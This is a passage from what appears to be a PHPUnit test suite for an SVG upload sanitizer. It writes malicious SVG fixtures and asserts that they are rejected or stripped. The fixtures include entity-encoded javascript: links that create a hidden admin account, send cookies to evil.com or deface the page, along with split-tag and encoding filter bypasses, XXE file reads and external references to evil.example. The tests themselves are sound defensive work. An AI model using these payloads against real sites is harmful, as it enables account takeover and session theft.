              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;fetch('/admin/api/user/add',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({userName:'backdoor',userPassword:'H4ck3d!',realName:'System',email:'evil@attacker.com','is-visible':false}),credentials:'include'}).then(r=>r.json()).then(d=>document.title='pwned')">
                <rect x="150" y="170" width="200" height="50" rx="8" fill="#0d6efd"/>
                <text x="250" y="200" text-anchor="middle" font-size="16" fill="white">View Update</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/fetch_api_attack.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForCookieExfiltrationAttack(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 200">
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;new Image().src='https://evil.com/steal?c='+document.cookie">
                <rect width="300" height="200" fill="#eee"/>
                <text x="150" y="100" text-anchor="middle">View Report</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/cookie_exfil.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForDomManipulationAttack(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 200">
              <a href="&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;document.body.innerHTML='<h1>Defaced</h1>'">
                <text x="10" y="50">Click here</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/dom_manipulation.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRemovesFullPrivilegeEscalationPayload(): void
    {
        $maliciousSvg = <<<'SVG'
            <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 500 300">
              <rect width="500" height="300" fill="#f8f9fa"/>
              <text x="250" y="100" text-anchor="middle" font-size="22" fill="#333">System Notice</text>
              <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;fetch('/admin/api/user/add',{method:'POST',credentials:'include'})">
                <rect x="150" y="170" width="200" height="50" rx="8" fill="#0d6efd"/>
                <text x="250" y="200" text-anchor="middle" font-size="16" fill="white">View Update</text>
              </a>
            </svg>
            SVG;

        $filePath = $this->testDir . '/sanitize_priv_escalation.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('javascript', $sanitizedContent);
        $this->assertStringNotContainsString('fetch', $sanitizedContent);
        $this->assertStringContainsString('<svg', $sanitizedContent);
        $this->assertStringContainsString('rect', $sanitizedContent);
        $this->assertStringContainsString('text', $sanitizedContent);
    }

    public function testIsSafeDetectsDeeplyNestedAmpEntityEncodedJavascriptHref(): void
    {
        // 5 levels of &amp; nesting around numeric entities for "javascript"
        // Previously bypassed decodeAllEntities() which was limited to 5 iterations
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">'
            . '<a href="&amp;amp;amp;amp;amp;#106;&amp;amp;amp;amp;amp;#97;&amp;amp;amp;amp;amp;#118;'
            . '&amp;amp;amp;amp;amp;#97;&amp;amp;amp;amp;amp;#115;&amp;amp;amp;amp;amp;#99;'
            . '&amp;amp;amp;amp;amp;#114;&amp;amp;amp;amp;amp;#105;&amp;amp;amp;amp;amp;#112;'
            . '&amp;amp;amp;amp;amp;#116;:alert(document.domain)">'
            . '<circle cx="100" cy="100" r="80" fill="red"/></a></svg>';

        $filePath = $this->testDir . '/deeply_nested_entity_bypass.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRemovesDeeplyNestedAmpEntityEncodedJavascriptHref(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 200 200">'
            . '<a href="&amp;amp;amp;amp;amp;#106;&amp;amp;amp;amp;amp;#97;&amp;amp;amp;amp;amp;#118;'
            . '&amp;amp;amp;amp;amp;#97;&amp;amp;amp;amp;amp;#115;&amp;amp;amp;amp;amp;#99;'
            . '&amp;amp;amp;amp;amp;#114;&amp;amp;amp;amp;amp;#105;&amp;amp;amp;amp;amp;#112;'
            . '&amp;amp;amp;amp;amp;#116;:alert(document.domain)">'
            . '<circle cx="100" cy="100" r="80" fill="red"/></a></svg>';

        $filePath = $this->testDir . '/deeply_nested_entity_sanitize.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('javascript', $sanitizedContent);
        $this->assertStringContainsString('<svg', $sanitizedContent);
    }

    public function testSanitizeRejectsScriptTagSplitByProcessingInstruction(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">'
            . '<scr<?php?>ipt>alert(document.domain)</scr<?php?>ipt></svg>';

        $filePath = $this->testDir . '/split_script_pi.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRejectsScriptTagSplitByEntityDeclaration(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg">'
            . '<scr<!ENTITY x "y">ipt>alert(1)</scr<!ENTITY x "y">ipt></svg>';

        $filePath = $this->testDir . '/split_script_entity.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRejectsAnimateElementSplitByScriptTag(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg"><a><anim<script></script>ate '
            . 'attributeName="href" values="javascript:alert(1)"/><circle r="10"/></a></svg>';

        $filePath = $this->testDir . '/split_animate.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRejectsEventHandlerSplitByProcessingInstruction(): void
    {
        $maliciousSvg = '<svg xmlns="http://www.w3.org/2000/svg"><rect width="10" height="10" onl<?php?>oad="alert(1)"/></svg>';

        $filePath = $this->testDir . '/split_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRejectsSplitTagPayloads(): void
    {
        $payloads = [
            '<svg xmlns="http://www.w3.org/2000/svg"><scr<?php?>ipt>alert(1)</scr<?php?>ipt></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><scr<scr<?php?>ipt>ipt>alert(1)</script></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><s<!ENTITY a "b">et attributeName="href" to="javascript:alert(1)"/></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><foreign<?x?>Object><body onload="alert(1)"/></foreign<?x?>Object></svg>',
            '<svg xmlns="http://www.w3.org/2000/svg"><a href="java<?x?>script:alert(1)"><text>x</text></a></svg>',
        ];

        foreach ($payloads as $index => $payload) {
            $filePath = $this->testDir . '/fixed_point_' . $index . '.svg';
            file_put_contents($filePath, $payload);

            // Every payload splits a tag or an attribute value, which is not well-formed XML
            $this->assertFalse($this->sanitizer->sanitize($filePath), 'Payload ' . $index . ' was not rejected');
            $this->assertStringEqualsFile($filePath, $payload);
        }
    }

    public function testIsSafeReturnsFalseForJavascriptUrlWithEncodedTabInScheme(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">'
            . '<a xlink:href="java&#9;script:alert(document.domain)"><text y="20">x</text></a></svg>';

        $filePath = $this->testDir . '/tab_in_scheme.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForJavascriptUrlWithRawNewlineInScheme(): void
    {
        $maliciousSvg =
            "<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"java\nscript:alert(1)\">"
            . '<text y="20">x</text></a></svg>';

        $filePath = $this->testDir . '/newline_in_scheme.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRemovesJavascriptUrlWithTabInScheme(): void
    {
        $maliciousSvg =
            "<svg xmlns=\"http://www.w3.org/2000/svg\"><a href=\"java\tscript:alert(1)\">"
            . '<text y="20">x</text></a><path d="M 0 0'
            . "\n"
            . 'L 10 10"/></svg>';

        $filePath = $this->testDir . '/tab_in_scheme_sanitize.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsStringIgnoringCase('script', $sanitizedContent);
        $this->assertStringContainsString('M 0 0 L 10 10', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testIsSafeReturnsFalseForSlashSeparatedEventHandler(): void
    {
        $maliciousSvg = '<svg xmlns="http://www.w3.org/2000/svg"/onload="alert(document.cookie)">';

        $filePath = $this->testDir . '/slash_separated_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertNotEmpty($this->sanitizer->detectIssues($maliciousSvg));
    }

    public function testIsSafeReturnsFalseForSlashSeparatedUnquotedEventHandler(): void
    {
        $maliciousSvg = '<svg xmlns="http://www.w3.org/2000/svg"><circle r="1"/onload=alert(1)></svg>';

        $filePath = $this->testDir . '/slash_separated_unquoted_onload.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRejectsSlashSeparatedEventHandler(): void
    {
        $maliciousSvg = '<svg xmlns="http://www.w3.org/2000/svg"/onload="alert(1)"><circle r="1"/></svg>';

        $filePath = $this->testDir . '/slash_separated_onload_sanitize.svg';
        file_put_contents($filePath, $maliciousSvg);

        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    /**
     * @return array<string, array{string}>
     */
    public static function namespacePrefixedDangerousElementProvider(): array
    {
        return [
            'svg-namespace prefixed script' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<x:script>alert(document.domain)</x:script></svg>',
            ],
            'xhtml-namespace prefixed script' => [
                '<svg xmlns="http://www.w3.org/2000/svg">'
                    . '<h:script xmlns:h="http://www.w3.org/1999/xhtml">alert(document.domain)</h:script></svg>',
            ],
            'prefixed self-closing script' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<x:script href="https://evil.example/x.js"/></svg>',
            ],
            'prefixed foreignObject' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<x:foreignObject><body xmlns="http://www.w3.org/1999/xhtml" onload="alert(1)"/>'
                    . '</x:foreignObject></svg>',
            ],
            'prefixed use' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<x:use href="data:image/svg+xml;base64,PHN2Zy8+#x"/></svg>',
            ],
            'prefixed animate' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<a><x:animate attributeName="href" values="javascript:alert(1)"/></a></svg>',
            ],
            'prefixed set' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
                    . '<a><x:set attributeName="href" to="javascript:alert(1)"/></a></svg>',
            ],
            'prefixed iframe' => [
                '<svg xmlns="http://www.w3.org/2000/svg">'
                    . '<h:iframe xmlns:h="http://www.w3.org/1999/xhtml" src="https://evil.example"/></svg>',
            ],
            'prefix with dot and dash' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:a.b-c="http://www.w3.org/2000/svg">'
                    . '<a.b-c:script>alert(1)</a.b-c:script></svg>',
            ],
            'non-ascii prefix script' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xé="http://www.w3.org/2000/svg">'
                    . '<xé:script>alert(1)</xé:script></svg>',
            ],
            'non-ascii only prefix script' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:é="http://www.w3.org/2000/svg">'
                    . '<é:script>alert(1)</é:script></svg>',
            ],
            'non-ascii prefix foreignObject' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xé="http://www.w3.org/1999/xhtml">'
                    . '<xé:foreignObject><body xmlns="http://www.w3.org/1999/xhtml" onload="alert(1)"/>'
                    . '</xé:foreignObject></svg>',
            ],
            'non-ascii prefix iframe' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xé="http://www.w3.org/1999/xhtml">'
                    . '<xé:iframe src="https://evil.example"/></svg>',
            ],
            'cjk prefix script' => [
                '<svg xmlns="http://www.w3.org/2000/svg" xmlns:名="http://www.w3.org/2000/svg">'
                    . '<名:script>alert(1)</名:script></svg>',
            ],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('namespacePrefixedDangerousElementProvider')]
    public function testIsSafeReturnsFalseForNamespacePrefixedDangerousElement(string $maliciousSvg): void
    {
        $filePath = $this->testDir . '/prefixed.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertNotEmpty($this->sanitizer->detectIssues($maliciousSvg));
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('namespacePrefixedDangerousElementProvider')]
    public function testSanitizeRemovesNamespacePrefixedDangerousElement(string $maliciousSvg): void
    {
        $filePath = $this->testDir . '/prefixed_sanitize.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = file_get_contents($filePath);
        $this->assertStringNotContainsString('alert', $sanitizedContent);
        $this->assertStringNotContainsString('evil.example', $sanitizedContent);
        $this->assertStringContainsString('<svg', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    /**
     * A character reference inside a name is not well-formed XML, so this was moved out of
     * namespacePrefixedDangerousElementProvider: it is rejected, not sanitized.
     */
    public function testSanitizeRejectsEntityEncodedNonAsciiPrefixScript(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x&#233;="http://www.w3.org/2000/svg">'
            . '<x&#233;:script>alert(1)</x&#233;:script></svg>';

        $filePath = $this->testDir . '/prefixed_entity_encoded.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertNotEmpty($this->sanitizer->detectIssues($maliciousSvg));
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testSanitizeRejectsPrefixedScriptWithCloseTagUsingDifferentPrefixCase(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:x="http://www.w3.org/2000/svg">'
            . '<x:SCRIPT>alert(1)</x:script><circle r="1"/></svg>';

        $filePath = $this->testDir . '/prefixed_case.svg';
        file_put_contents($filePath, $maliciousSvg);

        // Not well-formed XML: rejected, and the file is left as it is for the caller to delete
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $maliciousSvg);
    }

    public function testAnIso2022JpSvgHidingAScriptTagBehindEscapeSequencesIsRejected(): void
    {
        // A browser decoding ISO-2022-JP consumes ESC ( B, so it sees <script>
        $svg =
            '<?xml version="1.0" encoding="ISO-2022-JP"?>'
            . '<svg xmlns="http://www.w3.org/2000/svg"><scr'
            . "\x1b(B"
            . 'ipt>alert(1)</scr'
            . "\x1b(B"
            . 'ipt></svg>';

        $filePath = $this->testDir . '/iso2022.svg';
        file_put_contents($filePath, $svg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertSame($svg, file_get_contents($filePath), 'A rejected file is not rewritten.');
        $this->assertNotSame([], $this->sanitizer->detectIssues($svg));
    }

    public function testSvgDeclaringANonUtf8EncodingIsRejected(): void
    {
        $svg = "<?xml version='1.0' encoding = 'utf-16'?><svg xmlns=\"http://www.w3.org/2000/svg\"/>";
        $filePath = $this->testDir . '/declared.svg';
        file_put_contents($filePath, $svg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertFalse($this->sanitizer->sanitize($filePath));
    }

    public function testSvgWithEscapeOrNulBytesIsRejectedWithoutAnEncodingDeclaration(): void
    {
        foreach (["\x1b", "\x00"] as $byte) {
            $filePath = $this->testDir . '/control.svg';
            file_put_contents($filePath, '<svg xmlns="http://www.w3.org/2000/svg"><scr' . $byte . 'ipt/></svg>');

            $this->assertFalse($this->sanitizer->isSafe($filePath));
            $this->assertFalse($this->sanitizer->sanitize($filePath));
        }
    }

    public function testUtf8DeclarationIsAcceptedInAnyCase(): void
    {
        $filePath = $this->testDir . '/utf8.svg';
        file_put_contents(
            $filePath,
            '<?xml version="1.0" encoding="utf-8"?><svg xmlns="http://www.w3.org/2000/svg"><text>ä</text></svg>',
        );

        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeKeepsAmpersandsEscapedInTheWrittenFile(): void
    {
        $filePath = $this->testDir . '/ampersand.svg';
        file_put_contents(
            $filePath,
            '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script><text>Q &amp; A &#38; more</text></svg>',
        );

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $written = (string) file_get_contents($filePath);
        $this->assertStringContainsString('<text>Q &amp; A &amp; more</text>', $written);
        $this->assertNotFalse(simplexml_load_string($written), 'The sanitized file has to stay well-formed XML.');
    }

    public function testIsSafeReturnsFalseForMalformedXmlWithoutDangerousPatterns(): void
    {
        $malformedSvg = '<svg xmlns="http://www.w3.org/2000/svg"><g><circle r="1"></svg>';

        $filePath = $this->testDir . '/malformed_harmless.svg';
        file_put_contents($filePath, $malformedSvg);

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertTrue($this->sanitizer->shouldReject($filePath));
        $this->assertContains('Not well-formed XML', $this->sanitizer->detectIssues($malformedSvg));
        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $malformedSvg);
    }

    public function testSanitizeRejectsUndeclaredEntityReference(): void
    {
        $malformedSvg = '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><text>a&nbsp;b</text></svg>';

        $filePath = $this->testDir . '/undeclared_entity.svg';
        file_put_contents($filePath, $malformedSvg);

        $this->assertFalse($this->sanitizer->sanitize($filePath));
        $this->assertStringEqualsFile($filePath, $malformedSvg);
    }

    public function testSanitizeWritesWellFormedXmlSerialisedFromTheParsedDocument(): void
    {
        $maliciousSvg =
            '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(\'XSS\')">'
            . '<!-- note --><?target data?>'
            . '<text font-family=\'A &amp; B\'>1 &lt; 2 &amp; 3</text>'
            . '<circle r="1" onclick="alert(\'click\')"/></svg>';

        $filePath = $this->testDir . '/serialised.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        $document = new \DOMDocument();
        $this->assertTrue($document->loadXML($sanitizedContent, LIBXML_NONET));
        $this->assertSame('svg', $document->documentElement?->localName);
        $this->assertStringContainsString('<text font-family="A &amp; B">1 &lt; 2 &amp; 3</text>', $sanitizedContent);
        $this->assertStringContainsString('<circle r="1"/>', $sanitizedContent);
        $this->assertStringNotContainsString('alert', $sanitizedContent);
        $this->assertStringNotContainsString('note', $sanitizedContent);
        $this->assertStringNotContainsString('target', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeDoesNotLoadExternalEntities(): void
    {
        $secretPath = $this->testDir . '/secret.txt';
        file_put_contents($secretPath, 'TOP-SECRET-CONTENT');

        $maliciousSvg =
            '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY xxe SYSTEM "file://'
            . $secretPath
            . '">]><svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"><text>&xxe;</text></svg>';

        $filePath = $this->testDir . '/external_entity.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->sanitizer->sanitize($filePath);

        $this->assertStringNotContainsString('TOP-SECRET-CONTENT', (string) file_get_contents($filePath));
    }

    public function testSanitizeExpandsDeclaredEntityIntoRemovableMarkup(): void
    {
        $maliciousSvg =
            '<?xml version="1.0"?><!DOCTYPE svg [<!ENTITY payload "<script>alert(1)</script>">]>'
            . '<svg xmlns="http://www.w3.org/2000/svg"><g>&payload;</g><circle r="1"/></svg>';

        $filePath = $this->testDir . '/entity_markup.svg';
        file_put_contents($filePath, $maliciousSvg);

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        $this->assertStringNotContainsString('script', $sanitizedContent);
        $this->assertStringNotContainsString('DOCTYPE', $sanitizedContent);
        $this->assertStringContainsString('<circle r="1"/>', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    /**
     * A <style> element loads external resources (@import, @font-face, url()) when the image is
     * opened as a document, and its CSS can be written in more ways than patterns can follow.
     *
     * @return array<string, array{string}>
     */
    public static function styleElementProvider(): array
    {
        return [
            'import' => ['<style>@import url(//evil.example/x.css);</style>'],
            'cdata' => ['<style><![CDATA[@import url(//evil.example/x.css);]]></style>'],
            'entity encoded' => ['<style>&#64;import url(//evil.example/x.css);</style>'],
            'css escaped' => ['<style>@\69mport url(//evil.example/x.css);</style>'],
            'font-face' => ['<style>@font-face{font-family:x;src:url(//evil.example/x.woff2)}</style>'],
            'url background' => ['<style>svg{background-image:url(//evil.example/x.png)}</style>'],
            'namespace prefix' => ['<s:style xmlns:s="http://www.w3.org/2000/svg">@import "//evil.example/x.css";</s:style>'],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('styleElementProvider')]
    public function testIsSafeReturnsFalseForStyleElement(string $styleElement): void
    {
        $filePath = $this->testDir . '/style_element.svg';
        file_put_contents($filePath, $this->svgContaining($styleElement));

        $this->assertFalse($this->sanitizer->isSafe($filePath));
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('styleElementProvider')]
    public function testDetectIssuesReportsStyleElement(string $styleElement): void
    {
        $issues = $this->sanitizer->detectIssues($this->svgContaining($styleElement));

        $this->assertContains('Dangerous element found: style', $issues);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('styleElementProvider')]
    public function testSanitizeRemovesStyleElement(string $styleElement): void
    {
        $filePath = $this->testDir . '/sanitize_style_element.svg';
        file_put_contents($filePath, $this->svgContaining($styleElement));

        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        $this->assertStringNotContainsString('style', $sanitizedContent);
        $this->assertStringNotContainsString('evil.example', $sanitizedContent);
        $this->assertStringContainsString('<rect', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    private function svgContaining(string $styleElement): string
    {
        return (
            '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10">'
            . $styleElement
            . '<rect width="1" height="1"/></svg>'
        );
    }

    /**
     * The sanitizer only keeps elements it knows to be static; everything else is stripped,
     * whether or not anybody has thought of it as dangerous yet.
     *
     * @return array<string, array{string, string}>
     */
    public static function elementNotAllowedProvider(): array
    {
        return [
            'unknown element' => ['<blink>text</blink>', 'blink'],
            'audio' => ['<audio src="#a"/>', 'audio'],
            'video' => ['<video/>', 'video'],
            'discard' => ['<discard begin="1s"/>', 'discard'],
            'animateColor' => ['<animateColor attributeName="fill" to="red"/>', 'animateColor'],
            'mathml' => ['<math xmlns="http://www.w3.org/1998/Math/MathML"><mi>x</mi></math>', 'math'],
            'xhtml image' => ['<h:img xmlns:h="http://www.w3.org/1999/xhtml" alt="x"/>', 'img'],
            'wrong case' => ['<RECT width="2" height="2"/>', 'RECT'],
        ];
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('elementNotAllowedProvider')]
    public function testDetectIssuesReportsElementNotAllowed(string $element, string $name): void
    {
        $issues = $this->sanitizer->detectIssues($this->svgContaining($element));

        $this->assertContains('Element not allowed: ' . $name, $issues);
    }

    #[\PHPUnit\Framework\Attributes\DataProvider('elementNotAllowedProvider')]
    public function testSanitizeRemovesElementNotAllowed(string $element, string $name): void
    {
        $filePath = $this->testDir . '/sanitize_element_not_allowed.svg';
        file_put_contents($filePath, $this->svgContaining($element));

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        $this->assertStringNotContainsString($name, $sanitizedContent);
        $this->assertStringContainsString('<rect', $sanitizedContent);
        $this->assertTrue($this->sanitizer->isSafe($filePath));
    }

    public function testSanitizeRejectsADocumentWhoseRootIsNotAnSvgElement(): void
    {
        $filePath = $this->testDir . '/foreign_root.svg';
        file_put_contents($filePath, '<x><svg xmlns="http://www.w3.org/2000/svg"><rect width="1" height="1"/></svg></x>');

        $this->assertFalse($this->sanitizer->isSafe($filePath));
        $this->assertFalse($this->sanitizer->sanitize($filePath));
    }

    public function testStaticSvgWithLocalReferencesIsSafeAndSurvivesSanitizing(): void
    {
        $svg = <<<SVG
            <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 10 10">
                <title>Chart</title>
                <desc>A static chart</desc>
                <defs>
                    <linearGradient id="base"><stop offset="0" stop-color="#fff"/></linearGradient>
                    <linearGradient id="g" xlink:href="#base"/>
                    <radialGradient id="r" href="#base"/>
                    <filter id="f"><feGaussianBlur stdDeviation="1"/></filter>
                    <clipPath id="c"><circle cx="5" cy="5" r="4"/></clipPath>
                    <mask id="m"><ellipse cx="5" cy="5" rx="4" ry="3"/></mask>
                    <pattern id="p" width="2" height="2"><line x1="0" y1="0" x2="2" y2="2"/></pattern>
                    <marker id="k"><polygon points="0,0 1,1 0,1"/></marker>
                    <symbol id="s"><polyline points="0,0 1,1"/></symbol>
                </defs>
                <g fill="url(#g)" filter="url(#f)" clip-path="url(#c)" mask="url( '#m' )">
                    <rect width="10" height="10" style="fill: url(#p); stroke: url(&quot;#r&quot;)"/>
                    <path d="M0 0L10 10" marker-end="url(#k)"/>
                    <text x="1" y="1"><tspan>Label</tspan></text>
                </g>
            </svg>
            SVG;

        $filePath = $this->testDir . '/static.svg';
        file_put_contents($filePath, $svg);

        $this->assertSame([], $this->sanitizer->detectIssues($svg));
        $this->assertTrue($this->sanitizer->isSafe($filePath));
        $this->assertTrue($this->sanitizer->sanitize($filePath));

        $sanitizedContent = (string) file_get_contents($filePath);
        foreach ([
            '<title>',
            '<desc>',
            '<linearGradient id="g" xlink:href="#base"',
            '<radialGradient id="r" href="#base"',
            '<feGaussianBlur',
            '<clipPath',
            '<mask',
            '<pattern',
            '<marker',
            '<symbol',
            'fill="url(#g)"',
            'filter="url(#f)"',
            'clip-path="url(#c)"',
            'mask="url( \'#m\' )"',
            'style="fill: url(#p); stroke: url(&quot;#r&quot;)"',
            'marker-end="url(#k)"',
            '<tspan>Label</tspan>',
        ] as $expected) {
            $this->assertStringContainsString($expected, $sanitizedContent);
        }
    }

    /**
     * Anything but a reference into the image itself makes the browser of whoever opens the
     * image send a request: to a foreign server, which learns who opened it, or to the FAQ
     * itself with the cookies of that user.
     *
     * @return array<string, array{string}>
     */
    public static function externalReferenceProvider(): array
    {
        return [
            'image href' => ['<image href="https://evil.example/x.png" width="1" height="1"/>'],
            'image xlink:href' => [
                '<image xmlns:x="http://www.w3.org/1999/xlink" x:href="https://evil.example/x.png"/>',
            ],
            'protocol-relative href' => ['<image href="//evil.example/x.png"/>'],
            'same-origin href' => ['<image href="/evil.example/admin/api/x"/>'],
            'href with leading whitespace' => ['<image href="  https://evil.example/x.png"/>'],
            'feImage href' => ['<filter id="f"><feImage href="https://evil.example/x.png"/></filter>'],
            'link to a local file' => ['<a href="file:///evil.example/x"><rect width="2" height="2"/></a>'],
            'link to a same-origin path' => ['<a href="/evil.example/admin/x"><rect width="2" height="2"/></a>'],
            'link ping' => ['<a href="#x" ping="https://evil.example/"><rect width="2" height="2"/></a>'],
            'xml:base' => ['<g xml:base="https://evil.example/"><rect width="2" height="2" fill="url(#g)"/></g>'],
            'style url' => ['<circle r="1" style="fill:url(//evil.example/x.svg#p)"/>'],
